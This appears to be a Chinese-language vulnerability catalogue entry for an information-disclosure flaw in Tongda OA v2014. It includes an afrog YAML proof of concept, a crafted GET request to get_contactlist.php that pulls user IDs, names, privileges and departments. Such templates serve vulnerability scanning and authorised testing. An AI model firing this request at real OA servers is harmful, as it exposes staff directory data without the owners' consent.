---
title: 'tongda-contact-list-disclosure: 通达OA v2014 get_contactlist.php 敏感信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-contact-list-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/XOBcUtNkYZrC3i9LZKOXA8L-ZKWfwtcgHc0Y9x8FkX2CqBkkCj4aO5ACc72z9u-cXa-q6iJzGuMaFd2ntjDOa0qsFZ9u00SGUvSCQpv6jDrlFG5zoIAV0JhQZY5pgvAiAEjGlnvCRz-lvsgn
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v2014-get_contactlist.php-%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2014%20get_contactlist.php%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/qq_44877321/article/details/129021869
- https://www.elecfans.com/d/2105719.html
- https://zhuanlan.zhihu.com/p/669821697
- https://github.com/Threekiii/Awesome-POC
- https://cn-sec.com/archives/1561987.html
- https://www.saury.net/poc-navigation
---

# tongda-contact-list-disclosure: 通达OA v2014 get_contactlist.php 敏感信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XOBcUtNkYZrC3i9LZKOXA8L-ZKWfwtcgHc0Y9x8FkX2CqBkkCj4aO5ACc72z9u-cXa-q6iJzGuMaFd2ntjDOa0qsFZ9u00SGUvSCQpv6jDrlFG5zoIAV0JhQZY5pgvAiAEjGlnvCRz-lvsgn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v2014 get_contactlist.php文件存在信息泄漏漏洞，攻击者通过漏洞可以获取敏感信息，进一步攻击app="TDXK-通达OA"

## PoC

```yaml
id: tongda-contact-list-disclosure

info:
  name: 通达OA v2014 get_contactlist.php 敏感信息泄漏漏洞
  author: zan8in
  severity: high
  verified: true
  description: |
    通达OA v2014 get_contactlist.php文件存在信息泄漏漏洞，攻击者通过漏洞可以获取敏感信息，进一步攻击
    app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2014%20get_contactlist.php%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /mobile/inc/get_contactlist.php?P=1&KWORD=%25&isuser_info=3
    expression: response.status == 200 && response.body.bcontains(b'"user_uid":') && response.body.bcontains(b'"user_name":') && response.body.bcontains(b'"priv_name":') && response.body.bcontains(b'"dept_name":')
expression: r0()
```

独立文件：[`pocs/2025/2025_tongda-contact-list-disclosure-通达oa-v2014-get-contactlist-php-敏感信息泄漏漏洞.yaml`](../../pocs/2025/2025_tongda-contact-list-disclosure-通达oa-v2014-get-contactlist-php-敏感信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-contact-list-disclosure.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v2014-get_contactlist.php-%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2014%20get_contactlist.php%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/qq_44877321/article/details/129021869
- https://www.elecfans.com/d/2105719.html
- https://zhuanlan.zhihu.com/p/669821697
- https://github.com/Threekiii/Awesome-POC
- https://cn-sec.com/archives/1561987.html
- https://www.saury.net/poc-navigation
